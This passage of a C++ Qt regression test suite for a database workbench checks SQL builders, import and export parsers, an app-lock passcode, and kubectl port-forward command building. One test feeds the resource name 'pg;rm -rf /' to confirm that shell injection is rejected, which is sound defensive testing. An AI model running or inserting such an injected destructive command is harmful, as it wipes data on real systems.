        QVERIFY(htmlErr.receivedHtmlInsteadOfJson);
        QVERIFY(htmlErr.error.contains(QStringLiteral("Login Required")));

        const auto parsedModels = quesail::parseAiModelListResponse(
            QByteArray(R"({"data":[{"id":"gpt-4o-mini"},{"id":"qwen2.5-coder:14b"}]})"), 200);
        QVERIFY(parsedModels.ok);
        QCOMPARE(parsedModels.modelIds, (QStringList{QStringLiteral("gpt-4o-mini"), QStringLiteral("qwen2.5-coder:14b")}));

        const QVector<quesail::AiHistoryEntry> hist{
            {QStringLiteral("h1"), QStringLiteral("2026-12-14T10:00:00Z"), QStringLiteral("prod-pg"),
             QStringLiteral("orders"), QStringLiteral("Find slow orders"), QStringLiteral("SELECT * FROM orders;")},
            {QStringLiteral("h2"), QStringLiteral("2026-12-14T10:01:00Z"), QStringLiteral("dev-mysql"),
             QStringLiteral("users"), QStringLiteral("Count signups"), QStringLiteral("SELECT COUNT(*) FROM users;")},
        };
        const auto roundtrip = quesail::parseAiHistoryEntries(quesail::serializeAiHistoryEntries(hist));
        QCOMPARE(roundtrip.size(), 2);
        const auto found = quesail::searchAiHistoryEntries(roundtrip, QStringLiteral("slow"), QStringLiteral("prod-pg"));
        QCOMPARE(found.size(), 1);
        QCOMPARE(found.at(0).id, QStringLiteral("h1"));
    }

    // BE2: IPv6 host authority formatting/parsing & CLI --connect parser (password stripped!)
    {
        QCOMPARE(quesail::formatHostPortAuthority(QStringLiteral("2001:db8::1"), 5432),
                 QStringLiteral("[2001:db8::1]:5432"));
        QString h;
        int p = 0;
        QVERIFY(quesail::parseHostPortAuthority(QStringLiteral("[::1]:3306"), h, p, 3306));
        QCOMPARE(h, QStringLiteral("::1"));
        QCOMPARE(p, 3306);
        QVERIFY(quesail::parseHostPortAuthority(QStringLiteral("2001:db8::42"), h, p, 5432));
        QCOMPARE(h, QStringLiteral("2001:db8::42"));
        QCOMPARE(p, 5432);

        const auto cli = quesail::parseCliConnectArguments({
            QStringLiteral("--connect"),
            QStringLiteral("postgresql://alice:topsecret@[2001:db8::1]:5433/appdb?currentSchema=analytics"),
            QStringLiteral("--read-only")
        });
        QVERIFY(cli.valid);
        QCOMPARE(cli.driver, quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(cli.host, QStringLiteral("2001:db8::1"));
        QCOMPARE(cli.port, 5433);
        QCOMPARE(cli.database, QStringLiteral("appdb"));
        QCOMPARE(cli.schema, QStringLiteral("analytics"));
        QVERIFY(cli.readOnly);
        QVERIFY(cli.strippedEmbeddedPassword);
    }

    // BE3 & BE4: Redshift Spectrum / Datashare catalog SQL & ClickHouse Nullable/LowCardinality unwrap
    {
        QVERIFY(quesail::buildRedshiftExternalSchemasSql(QStringLiteral("dev")).contains(QStringLiteral("svv_external_schemas")));
        QVERIFY(quesail::buildRedshiftExternalTablesSql(QStringLiteral("spectrum_s3")).contains(QStringLiteral("svv_external_tables")));
        QVERIFY(quesail::buildRedshiftDatasharesCatalogSql(true).contains(QStringLiteral("share_type = 'INBOUND'")));

        const auto unwrapped = quesail::unwrapOlapColumnType(QStringLiteral("LowCardinality(Nullable(Decimal(18, 4)))"));
        QVERIFY(unwrapped.lowCardinality);
        QVERIFY(unwrapped.nullable);
        QCOMPARE(unwrapped.baseType, QStringLiteral("Decimal(18, 4)"));
    }

    // BE5 & BE6: CSV quoting policy & JSON/NDJSON bulk import inference
    {
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("alice"), false, false, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly),
                 QStringLiteral("\"alice\""));
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("42.5"), true, false, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly),
                 QStringLiteral("42.5"));
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QString{}, false, true, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly, QStringLiteral("NULL")),
                 QStringLiteral("NULL"));

        const QByteArray ndjson("{\"id\":1,\"price\":10,\"meta\":{\"ok\":true}}\n{\"id\":2,\"price\":12.5,\"name\":\"a\"}\n");
        const auto preview = quesail::parseJsonBulkImportPreview(ndjson);
        QVERIFY(preview.valid);
        QVERIFY(preview.isNdjson);
        QCOMPARE(preview.columns, (QStringList{QStringLiteral("id"), QStringLiteral("price"), QStringLiteral("meta"), QStringLiteral("name")}));
        QCOMPARE(preview.inferredTypes.at(0), QStringLiteral("INTEGER"));
        QCOMPARE(preview.inferredTypes.at(1), QStringLiteral("DOUBLE"));
        QCOMPARE(preview.inferredTypes.at(2), QStringLiteral("JSON"));
        QCOMPARE(preview.inferredTypes.at(3), QStringLiteral("TEXT"));
    }

    // BE7 & BE8 & BE9: Session temp table extraction, view source literal preservation & script label
    {
        const QString sql = QStringLiteral(
            "CREATE TEMP TABLE tmp_orders (order_id BIGINT PRIMARY KEY, total NUMERIC(12,2));\n"
            "CREATE TABLE #stage_items (item_id INT, sku VARCHAR(64));");
        const auto temps = quesail::extractSessionTempTablesFromSql(sql, quesail::DatabaseKind::SQLServer, QStringLiteral("app"), QStringLiteral("dbo"));
        QCOMPARE(temps.size(), 2);
        QCOMPARE(temps.at(0).name, QStringLiteral("tmp_orders"));
        QCOMPARE(temps.at(0).columns.size(), 2);
        QCOMPARE(temps.at(1).name, QStringLiteral("#stage_items"));

        const QString normalized = quesail::normalizeViewSourcePreservingLiterals(
            QStringLiteral("SELECT * FROM t   \r\nWHERE msg = 'keep   spaces'   \nAND note = $$line \n keep$$  "));
        QVERIFY(normalized.contains(QStringLiteral("'keep   spaces'")));
        QVERIFY(normalized.contains(QStringLiteral("$$line \n keep$$")));
        QVERIFY(!normalized.contains(QStringLiteral("t   \n")));

        QCOMPARE(quesail::formatScriptPickerEntryLabel(QStringLiteral("daily.sql"), QStringLiteral("pg-prod"), QStringLiteral("analytics"), QStringLiteral("public")),
                 QStringLiteral("daily.sql  [pg-prod / analytics.public]"));
    }

    // BE10-BE13: Oracle DB links, Quick DDL SQL, PG privilege schema filter, lazy expand, table overview, tab dedup, updater timeout & backup dir
    {
        QVERIFY(quesail::buildOracleDbLinksCatalogSql(QStringLiteral("fin"), true).contains(QStringLiteral("UPPER('PUBLIC')")));
        QCOMPARE(quesail::buildQuickObjectDdlPreviewSql(quesail::DatabaseKind::MySQL, QStringLiteral("shop"), QStringLiteral("orders"), QStringLiteral("table")),
                 QStringLiteral("SHOW CREATE TABLE `shop`.`orders`;"));

        const QString pgPriv = quesail::buildPostgresSchemasCatalogSql({true, false, true, {}, 200, 0});
        QVERIFY(pgPriv.contains(QStringLiteral("has_schema_privilege(current_user, n.oid, 'USAGE')")));

        QVERIFY(!quesail::shouldFetchChildrenOnNodeExpand(true, false, false));
        QVERIFY(quesail::shouldFetchChildrenOnNodeExpand(true, false, true));

        const auto overview = quesail::filterAndSortTableOverview({
            {QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("订单主表"), QStringLiteral("InnoDB"), 50000, 10485760},
            {QStringLiteral("public"), QStringLiteral("users"), QStringLiteral("用户"), QStringLiteral("InnoDB"), 120000, 4096000},
        }, QStringLiteral("订单"), quesail::TableOverviewSortField::RowCount, false);
        QCOMPARE(overview.size(), 1);
        QCOMPARE(overview.at(0).name, QStringLiteral("orders"));

        const QString tabKey = quesail::ui::makeWorkspaceObjectTabKey(
            QStringLiteral("p1"), QStringLiteral("AppDb"), QStringLiteral("Public"), QStringLiteral("Definition"), QStringLiteral("Orders"));
        QCOMPARE(quesail::ui::findExistingWorkspaceTabByKey({QStringLiteral("other"), tabKey}, tabKey), 1);

        const auto timeouts = quesail::normalizeUpdateTransferTimeouts({100, 9999999});
        QCOMPARE(timeouts.connectTimeoutMs, 2000);
        QCOMPARE(timeouts.readTimeoutMs, 600000);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::ui::resolvePersistentBackupDirectory(QStringLiteral("/nonexistent/path/xyz"), dir.path(), QStringLiteral("/tmp")),
                 QFileInfo(dir.path()).absoluteFilePath());
    }
}

void WorkbenchRegressionTest::testSprintBEBugFixesAndRegressions() {
    // Regression BE1 & BE2: Invalid JSON model list rejected; bad CLI protocol & missing host rejected cleanly
    {
        QVERIFY(!quesail::parseAiModelListResponse(QByteArray("{not_json"), 502).ok);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--read-only")}).valid);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--connect"), QStringLiteral("ftp://host/db")}).valid);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--connect"), QStringLiteral("postgresql:///onlydb")}).valid);
    }

    // Regression BE3 & BE4: Empty Redshift schema returns empty; non-wrapped OLAP type unchanged
    {
        QVERIFY(quesail::buildRedshiftExternalTablesSql(QStringLiteral("   ")).isEmpty());
        const auto plain = quesail::unwrapOlapColumnType(QStringLiteral("UInt64"));
        QVERIFY(!plain.nullable && !plain.lowCardinality);
        QCOMPARE(plain.baseType, QStringLiteral("UInt64"));
    }

    // Regression BE5 & BE6 & BE7: CSV All quoting quotes numeric/null too; empty/bad JSON returns invalid; temp table skips CONSTRAINT lines
    {
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("42"), true, false, QLatin1Char(','), quesail::CsvQuotingPolicy::All),
                 QStringLiteral("\"42\""));
        QVERIFY(!quesail::parseJsonBulkImportPreview(QByteArray("   ")).valid);
        QVERIFY(!quesail::parseJsonBulkImportPreview(QByteArray("[1, 2, 3]")).valid);

        const auto temps = quesail::extractSessionTempTablesFromSql(
            QStringLiteral("CREATE TEMPORARY TABLE t1 (id INT, CONSTRAINT pk_t1 PRIMARY KEY (id));"),
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(temps.size(), 1);
        QCOMPARE(temps.at(0).columns.size(), 1);
    }

    // Regression BE12 & BE13: Empty profile/object returns empty key; control chars rejected in backup dir
    {
        QVERIFY(quesail::ui::makeWorkspaceObjectTabKey(QString{}, QStringLiteral("db"), QStringLiteral("s"), QStringLiteral("table"), QStringLiteral("t")).isEmpty());
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::ui::resolvePersistentBackupDirectory(QStringLiteral("/bad\npath"), dir.path(), QStringLiteral("/tmp")),
                 QFileInfo(dir.path()).absoluteFilePath());
    }
}

void WorkbenchRegressionTest::testSprintBFFeatures() {
    // BF1: PostgreSQL RLS SQL generation & MySQL schema grant wildcard escaping
    {
        const QString listSql = quesail::buildPgListPoliciesSql(QStringLiteral("public"), QStringLiteral("orders"));
        QVERIFY(listSql.contains(QStringLiteral("pg_catalog.pg_policies")));
        QVERIFY(listSql.contains(QStringLiteral("schemaname = 'public'")));
        QVERIFY(listSql.contains(QStringLiteral("tablename = 'orders'")));

        const QString enableSql = quesail::buildPgToggleRlsSql(QStringLiteral("public"), QStringLiteral("orders"), true, true);
        QVERIFY(enableSql.contains(QStringLiteral("ENABLE ROW LEVEL SECURITY")));
        QVERIFY(enableSql.contains(QStringLiteral("FORCE ROW LEVEL SECURITY")));

        quesail::PgRlsPolicyEntry pol;
        pol.policyName = QStringLiteral("tenant_isolation");
        pol.command = QStringLiteral("SELECT");
        pol.permissive = true;
        pol.roles = QStringList{QStringLiteral("app_user")};
        pol.usingExpr = QStringLiteral("tenant_id = current_setting('app.tenant_id')::int");
        const QString createSql = quesail::buildPgCreateRlsPolicySql(QStringLiteral("public"), QStringLiteral("orders"), pol);
        QVERIFY(createSql.contains(QStringLiteral("CREATE POLICY \"tenant_isolation\" ON \"public\".\"orders\"")));
        QVERIFY(createSql.contains(QStringLiteral("FOR SELECT TO \"app_user\"")));
        QVERIFY(createSql.contains(QStringLiteral("USING (tenant_id = current_setting('app.tenant_id')::int)")));

        QCOMPARE(quesail::buildPgDropRlsPolicySql(QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("tenant_isolation"), true),
                 QStringLiteral("DROP POLICY IF EXISTS \"tenant_isolation\" ON \"public\".\"orders\";"));

        QCOMPARE(quesail::escapeMysqlGrantSchemaPattern(QStringLiteral("app_prod%")),
                 QStringLiteral("app\\_prod\\%"));
        const QString grantSql = quesail::buildMysqlSchemaGrantSql(
            QStringLiteral("'alice'@'%'"), QStringLiteral("app_prod"),
            QStringList{QStringLiteral("SELECT"), QStringLiteral("INSERT")}, false, true);
        QVERIFY(grantSql.contains(QStringLiteral("ON `app\\_prod`.* TO 'alice'@'%'")));
        QVERIFY(grantSql.contains(QStringLiteral("INSERT, SELECT")) || grantSql.contains(QStringLiteral("SELECT")));
    }

    // BF2: PostgreSQL materialized view indexes introspection SQL
    {
        const QString mvIdxSql = quesail::buildPostgresMaterializedViewIndexesSql(
            QStringLiteral("analytics"), QStringLiteral("mv_daily_sales"));
        QVERIFY(mvIdxSql.contains(QStringLiteral("tbl.relkind = 'm'")));
        QVERIFY(mvIdxSql.contains(QStringLiteral("pg_catalog.pg_get_indexdef")));
        QVERIFY(mvIdxSql.contains(QStringLiteral("mv_daily_sales")));
    }

    // BF3: Result grid find-and-replace preview planner & Excel drag-fill series generator
    {
        QStandardItemModel model(3, 2);
        model.setData(model.index(0, 0), QStringLiteral("foo_1"));
        model.setData(model.index(1, 0), QStringLiteral("bar_2"));
        model.setData(model.index(2, 0), QStringLiteral("FOO_3"));
        model.setData(model.index(0, 1), QVariant()); // NULL must not be overwritten

        const auto plan = quesail::ui::planGridFindAndReplace(
            &model, QStringLiteral("foo"), QStringLiteral("baz"), false, false, 0, 100);
        QCOMPARE(plan.scannedCells, 3);
        QCOMPARE(plan.matchedCount, 2);
        QCOMPARE(plan.previewEdits.size(), 2);
        QCOMPARE(plan.previewEdits.at(0).afterText, QStringLiteral("baz_1"));
        QCOMPARE(plan.previewEdits.at(1).afterText, QStringLiteral("baz_3"));

        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("10"), QStringLiteral("20")}, 5),
                 (QStringList{QStringLiteral("10"), QStringLiteral("20"), QStringLiteral("30"), QStringLiteral("40"), QStringLiteral("50")}));
        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("2026-01-01"), QStringLiteral("2026-01-08")}, 3),
                 (QStringList{QStringLiteral("2026-01-01"), QStringLiteral("2026-01-08"), QStringLiteral("2026-01-15")}));
        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("row_01"), QStringLiteral("row_02")}, 4),
                 (QStringList{QStringLiteral("row_01"), QStringLiteral("row_02"), QStringLiteral("row_03"), QStringLiteral("row_04")}));
    }

    // BF4 & BF5 & BF6: MySQL dump transaction flags, MONEY edit precision, structured diagnostic notice
    {
        const QStringList innodbFlags = quesail::buildMysqlDumpTransactionFlags(
            quesail::MysqlDumpConsistencyMode::Auto, QStringLiteral("InnoDB"), true, 1);
        QVERIFY(innodbFlags.contains(QStringLiteral("--single-transaction")));
        QVERIFY(!innodbFlags.contains(QStringLiteral("--lock-tables")));
        QVERIFY(innodbFlags.contains(QStringLiteral("--flush-logs")));
        QVERIFY(innodbFlags.contains(QStringLiteral("--set-gtid-purged=OFF")));

        const QStringList myisamFlags = quesail::buildMysqlDumpTransactionFlags(
            quesail::MysqlDumpConsistencyMode::Auto, QStringLiteral("MyISAM"), false, 0);
        QVERIFY(myisamFlags.contains(QStringLiteral("--lock-tables")));
        QVERIFY(!myisamFlags.contains(QStringLiteral("--single-transaction")));

        const auto m1 = quesail::parseMoneyColumnEditValue(QStringLiteral("($1,234.5678)"), 4);
        QVERIFY(m1.valid);
        QVERIFY(m1.isNegative);
        QCOMPARE(m1.normalizedDecimal, QStringLiteral("-1234.5678"));
        QCOMPARE(m1.sqlLiteral, QStringLiteral("CAST('-1234.5678' AS MONEY)"));

        const auto mLarge = quesail::parseMoneyColumnEditValue(QStringLiteral("99999999999999.1234"), 4);
        QVERIFY(mLarge.valid);
        QCOMPARE(mLarge.normalizedDecimal, QStringLiteral("99999999999999.1234"));

        quesail::ServerDiagnosticNotice notice;
        notice.severity = QStringLiteral("ERROR");
        notice.sqlState = QStringLiteral("23505");
        notice.message = QStringLiteral("duplicate key value violates unique constraint");
        notice.detail = QStringLiteral("Key (id)=(42) already exists.");
        notice.hint = QStringLiteral("Choose a distinct primary key.");
        notice.position = QStringLiteral("15");
        const QString formatted = quesail::formatServerDiagnosticNotice(notice);
        QVERIFY(formatted.contains(QStringLiteral("[ERROR 23505] duplicate key value")));
        QVERIFY(formatted.contains(QStringLiteral("Detail: Key (id)=(42)")));
        QVERIFY(formatted.contains(QStringLiteral("Hint: Choose a distinct primary key.")));
        QVERIFY(formatted.contains(QStringLiteral("Position: 15")));
    }

    // BF7 & BF8 & BF9: PHP serialized NUL-byte safe preview/round-trip, navigator filter empty-state, kubectl port-forward
    {
        QByteArray rawPhp("O:3:\"Foo\":1:{s:8:\"");
        rawPhp.append('\0');
        rawPhp.append("Foo");
        rawPhp.append('\0');
        rawPhp.append("bar\";i:1;}");
        const auto preview = quesail::inspectPhpSerializedRedisValue(rawPhp);
        QVERIFY(preview.looksLikePhpSerialized);
        QVERIFY(preview.containsNullBytes);
        QVERIFY(preview.displayPreview.contains(QStringLiteral("\\0Foo\\0bar")));
        QCOMPARE(quesail::decodePhpSerializedNulEscapes(preview.displayPreview), rawPhp);

        const auto emptyState = quesail::evaluateNavigatorEmptyFilterState(QStringLiteral("missing_tbl"), 120, 0);
        QVERIFY(emptyState.hasActiveFilter);
        QVERIFY(emptyState.shouldOfferClearFilter);
        QVERIFY(!emptyState.hintMessage.isEmpty());

        const auto merged = quesail::mergeRefreshedSchemaDropdown(
            QStringList{QStringLiteral("zeta"), QStringLiteral("public"), QStringLiteral("alpha")},
            QStringLiteral("zeta"), QStringLiteral("public"));
        QCOMPARE(merged.sortedSchemas, (QStringList{QStringLiteral("alpha"), QStringLiteral("public"), QStringLiteral("zeta")}));
        QCOMPARE(merged.selectedSchema, QStringLiteral("zeta"));
        QVERIFY(!merged.previousSelectionLost);

        quesail::KubePortForwardSpec spec;
        spec.contextName = QStringLiteral("prod-eks");
        spec.namespaceName = QStringLiteral("db");
        spec.resourceType = QStringLiteral("svc");
        spec.resourceName = QStringLiteral("pg-primary");
        spec.localPort = 15432;
        spec.remotePort = 5432;
        const auto cmd = quesail::buildKubePortForwardCommand(spec);
        QVERIFY(cmd.valid);
        QCOMPARE(cmd.arguments, (QStringList{
            QStringLiteral("--context"), QStringLiteral("prod-eks"),
            QStringLiteral("-n"), QStringLiteral("db"),
            QStringLiteral("port-forward"),
            QStringLiteral("--address"), QStringLiteral("127.0.0.1"),
            QStringLiteral("svc/pg-primary"),
            QStringLiteral("15432:5432")
        }));
    }

    // BF10 & BF11 & BF12: App idle screen-lock hashed passcode, DBF binary preview, Snippets sync bundle
    {
        const AppLockConfig lockCfg = configureAppLockPasscode(QStringLiteral("2580"), true, true, 10);
        QVERIFY(lockCfg.enabled);
        QVERIFY(lockCfg.lockOnColdStart);
        QVERIFY(!lockCfg.passcodeSaltHex.isEmpty());
        QVERIFY(!lockCfg.passcodeHashHex.isEmpty());
        QVERIFY(lockCfg.passcodeHashHex != QStringLiteral("2580"));
        QVERIFY(verifyAppLockPasscode(lockCfg, QStringLiteral("2580")));
        QVERIFY(!verifyAppLockPasscode(lockCfg, QStringLiteral("0000")));
        QVERIFY(!shouldTriggerIdleScreenLock(lockCfg, 599, false));
        QVERIFY(shouldTriggerIdleScreenLock(lockCfg, 600, false));
        QVERIFY(!shouldTriggerIdleScreenLock(lockCfg, 1200, true));

        ApplicationSettings s;
        s.appLockEnabled = true;
        s.appLockOnColdStart = true;
        s.appLockIdleMinutes = 20;
        s.autoDetectUniqueKey = false;
        s.appLockSaltHex = lockCfg.passcodeSaltHex;
        s.appLockHashHex = lockCfg.passcodeHashHex;
        const QByteArray exportedSettings = exportSanitizedSettingsBundle(s);
        ApplicationSettings importedSettings;
        QVERIFY(importSanitizedSettingsBundle(exportedSettings, importedSettings));
        QCOMPARE(importedSettings.autoDetectUniqueKey, false);
        QCOMPARE(importedSettings.appLockIdleMinutes, 20);
        QVERIFY(importedSettings.appLockHashHex.isEmpty());

        // Minimal valid DBF v3 file with 2 fields (ID Numeric 4, FLAG Logical 1) & 1 active + 1 deleted record
        QByteArray dbf(32 + 64 + 1 + 2 * 6, '\0');
        dbf[0] = 0x03;
        qToLittleEndian<quint32>(2, reinterpret_cast<uchar *>(dbf.data() + 4));
        qToLittleEndian<quint16>(97, reinterpret_cast<uchar *>(dbf.data() + 8));
        qToLittleEndian<quint16>(6, reinterpret_cast<uchar *>(dbf.data() + 10));
        memcpy(dbf.data() + 32, "ID\0\0\0\0\0\0\0\0\0", 11);
        dbf[32 + 11] = 'N';
        dbf[32 + 16] = 4;
        memcpy(dbf.data() + 64, "OK\0\0\0\0\0\0\0\0\0", 11);
        dbf[64 + 11] = 'L';
        dbf[64 + 16] = 1;
        dbf[96] = 0x0D;
        // Record 0: active ' ', ID ' 123', OK 'T' (6 bytes total)
        memcpy(dbf.data() + 97, "  123T", 6);
        // Record 1: deleted '*', ID ' 999', OK 'F' (6 bytes total)
        memcpy(dbf.data() + 103, "* 999F", 6);
        const auto dbfPreview = quesail::parseDbfPreview(dbf);
        QVERIFY(dbfPreview.valid);
        QCOMPARE(dbfPreview.fields.size(), 2);
        QCOMPARE(dbfPreview.fields.at(0).name, QStringLiteral("ID"));
        QCOMPARE(dbfPreview.rows.size(), 1);
        QCOMPARE(dbfPreview.rows.at(0), (QStringList{QStringLiteral("123"), QStringLiteral("true")}));

        quesail::QuerySnippetLibrary srcLib;
        srcLib.groups.append({QStringLiteral("g1"), QStringLiteral("p1"), QStringLiteral("db1"), QString{}, QStringLiteral("Core")});
        srcLib.snippets.append({QStringLiteral("s1"), QStringLiteral("p1"), QStringLiteral("db1"), QStringLiteral("g1"),
                                QStringLiteral("active_users"), QStringLiteral("Count"), QStringLiteral("SELECT count(*) FROM users;"), false});
        const QJsonObject syncBundle = quesail::exportSnippetsSyncBundle(srcLib, QStringLiteral("team-a"));
        quesail::QuerySnippetLibrary dstLib;
        const auto syncRes = quesail::importSnippetsSyncBundle(dstLib, syncBundle, true);
        QCOMPARE(syncRes.added, 1);
        QCOMPARE(dstLib.snippets.size(), 1);
        QCOMPARE(dstLib.snippets.at(0).name, QStringLiteral("active_users"));
    }

    // BF13 & BF14: Supavisor pooler mode validation, unified text diff, Elasticsearch search DSL
    {
        const auto poolWarn = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("aws-0-ap-southeast-1.pooler.supabase.com"),
            6543, QStringLiteral("postgres"), quesail::SupavisorPoolMode::Transaction);
        QVERIFY(poolWarn.isSupabasePooler);
        QCOMPARE(poolWarn.mode, quesail::SupavisorPoolMode::Transaction);
        QVERIFY(!poolWarn.usernameHasProjectRef);
        QVERIFY(!poolWarn.warnings.isEmpty());

        const auto poolOk = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("aws-0-us-east-1.pooler.supabase.com"),
            5432, QStringLiteral("postgres.projref123"), quesail::SupavisorPoolMode::Session);
        QVERIFY(poolOk.isSupabasePooler);
        QVERIFY(poolOk.usernameHasProjectRef);
        QVERIFY(poolOk.warnings.isEmpty());

        const auto diff = quesail::computeUnifiedTextDiff(
            QStringLiteral("line1\nold_line\nline3"),
            QStringLiteral("line1\nnew_line\nline3"),
            QStringLiteral("v1.sql"), QStringLiteral("v2.sql"));
        QCOMPARE(diff.removedLines, 1);
        QCOMPARE(diff.addedLines, 1);
        QCOMPARE(diff.unchangedLines, 2);
        QVERIFY(diff.unifiedText.contains(QStringLiteral("--- v1.sql")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("+++ v2.sql")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("-old_line")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("+new_line")));

        const QJsonObject esBody = quesail::buildElasticsearchSearchBody(
            QStringLiteral("status:500"), QStringList{QStringLiteral("@timestamp"), QStringLiteral("message")},
            QStringLiteral("@timestamp"), true, 20, 50);
        QCOMPARE(esBody.value(QStringLiteral("from")).toInt(), 20);
        QCOMPARE(esBody.value(QStringLiteral("size")).toInt(), 50);
        QCOMPARE(esBody.value(QStringLiteral("query")).toObject().value(QStringLiteral("query_string")).toObject().value(QStringLiteral("query")).toString(),
                 QStringLiteral("status:500"));
        QCOMPARE(esBody.value(QStringLiteral("_source")).toArray().size(), 2);
    }
}

void WorkbenchRegressionTest::testSprintBFBugFixesAndRegressions() {
    // Regression BF1 & BF2: Reject invalid PG/MySQL identifiers & NUL injection
    {
        bool threw = false;
        try {
            (void)quesail::buildPgDropRlsPolicySql(QStringLiteral("public"), QString(), QStringLiteral("p1"), true);
        } catch (const std::exception &) {
            threw = true;
        }
        QVERIFY(threw);

        bool threwMatView = false;
        try {
            (void)quesail::buildPostgresMaterializedViewIndexesSql(QStringLiteral("bad") + QChar::Null + QStringLiteral("s"), QStringLiteral("mv"));
        } catch (const std::exception &) {
            threwMatView = true;
        }
        QVERIFY(threwMatView);
    }

    // Regression BF3 & BF5: Find/replace honors targetColumn and cap; MONEY rejects invalid alpha & extra precision
    {
        QStandardItemModel model(2, 2);
        model.setData(model.index(0, 0), QStringLiteral("hit"));
        model.setData(model.index(0, 1), QStringLiteral("hit"));
        model.setData(model.index(1, 0), QStringLiteral("hit"));
        const auto cappedPlan = quesail::ui::planGridFindAndReplace(
            &model, QStringLiteral("hit"), QStringLiteral("done"), true, true, 0, 1);
        QCOMPARE(cappedPlan.matchedCount, 2);
        QCOMPARE(cappedPlan.previewEdits.size(), 1);
        QVERIFY(cappedPlan.capped);

        QVERIFY(!quesail::parseMoneyColumnEditValue(QStringLiteral("12.34567"), 4).valid);
        QVERIFY(!quesail::parseMoneyColumnEditValue(QStringLiteral("abc"), 4).valid);
        const auto zeroNeg = quesail::parseMoneyColumnEditValue(QStringLiteral("-0.00"), 4);
        QVERIFY(zeroNeg.valid);
        QVERIFY(!zeroNeg.isNegative);
        QCOMPARE(zeroNeg.normalizedDecimal, QStringLiteral("0.00"));
    }

    // Regression BF9 & BF10 & BF11: Reject kubectl shell injection, empty passcode unlock, truncated DBF header
    {
        quesail::KubePortForwardSpec badKube;
        badKube.resourceName = QStringLiteral("pg;rm -rf /");
        badKube.localPort = 5432;
        badKube.remotePort = 5432;
        QVERIFY(!quesail::buildKubePortForwardCommand(badKube).valid);

        const AppLockConfig emptyPassCfg = configureAppLockPasscode(QStringLiteral("   "), true, true, 5);
        QVERIFY(!emptyPassCfg.enabled);
        QVERIFY(!verifyAppLockPasscode(emptyPassCfg, QStringLiteral("anything")));

        QVERIFY(!quesail::parseDbfPreview(QByteArray("BAD")).valid);
    }

    // Regression BF12 & BF13 & BF14: Skip conflicting snippet when overwrite=false; non-Supabase host ignored; empty ES query defaults match_all
    {
        quesail::QuerySnippetLibrary lib;
        lib.snippets.append({QStringLiteral("s1"), QStringLiteral("p1"), QStringLiteral("db1"), QString{},
                             QStringLiteral("q1"), QStringLiteral("old"), QStringLiteral("SELECT 1;"), false});
        quesail::QuerySnippetLibrary updatedSrc = lib;
        updatedSrc.snippets[0].sql = QStringLiteral("SELECT 2;");
        const QJsonObject bundle = quesail::exportSnippetsSyncBundle(updatedSrc);
        const auto skipRes = quesail::importSnippetsSyncBundle(lib, bundle, false);
        QCOMPARE(skipRes.unchanged, 1);
        QCOMPARE(lib.snippets.at(0).sql, QStringLiteral("SELECT 1;"));

        const auto nonSupabase = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("db.internal"), 5432, QStringLiteral("postgres"), quesail::SupavisorPoolMode::None);
        QVERIFY(!nonSupabase.isSupabasePooler);
        QVERIFY(nonSupabase.warnings.isEmpty());

        const QJsonObject esMatchAll = quesail::buildElasticsearchSearchBody(QStringLiteral("   "));
        QVERIFY(esMatchAll.value(QStringLiteral("query")).toObject().contains(QStringLiteral("match_all")));
    }
}

void WorkbenchRegressionTest::testSprintBGFeatures() {
    // BG1 & BG15b: pg_cron scheduler SQL & DuckDB extension INSTALL/LOAD SQL
    {
        const QString listSql = quesail::buildPgCronListJobsSql(true);
        QVERIFY(listSql.contains(QStringLiteral("cron.job")));
        QVERIFY(listSql.contains(QStringLiteral("cron.job_run_details")));

        const QString schedSql = quesail::buildPgCronScheduleJobSql(
            QStringLiteral("nightly_vacuum"),
            QStringLiteral("0 3 * * *"),
            QStringLiteral("VACUUM ANALYZE public.events;"),
            QStringLiteral("analytics"));
        QVERIFY(schedSql.contains(QStringLiteral("cron.schedule_in_database")));
        QVERIFY(schedSql.contains(QStringLiteral("'nightly_vacuum'")));
        QCOMPARE(quesail::buildPgCronUnscheduleSql(QStringLiteral("42"), true),
                 QStringLiteral("SELECT cron.unschedule(42);"));

        const QStringList duckExt = quesail::buildDuckDbExtensionSql(
            QStringLiteral("postgres_scanner"), true, QStringLiteral("core"));
        QCOMPARE(duckExt, (QStringList{
            QStringLiteral("INSTALL postgres_scanner FROM core;"),
            QStringLiteral("LOAD postgres_scanner;")
        }));
    }

    // BG2 & BG3: FDW password redaction, PG table ACL SQL, MySQL/MariaDB roles
    {
        const QString redacted = quesail::redactPgUserMappingOptions(QStringList{
            QStringLiteral("user='alice'"),
            QStringLiteral("password='super_secret_pw'"),
            QStringLiteral("sslmode='require'")
        });
        QVERIFY(redacted.contains(QStringLiteral("user='alice'")));
        QVERIFY(redacted.contains(QStringLiteral("password='******'")));
        QVERIFY(!redacted.contains(QStringLiteral("super_secret_pw")));

        const QString grantTbl = quesail::buildPgTablePrivilegeSql(
            QStringLiteral("public"), QStringLiteral("invoices"),
            QStringLiteral("analyst"),
            QStringList{QStringLiteral("SELECT"), QStringLiteral("INSERT")},
            true, true, false);
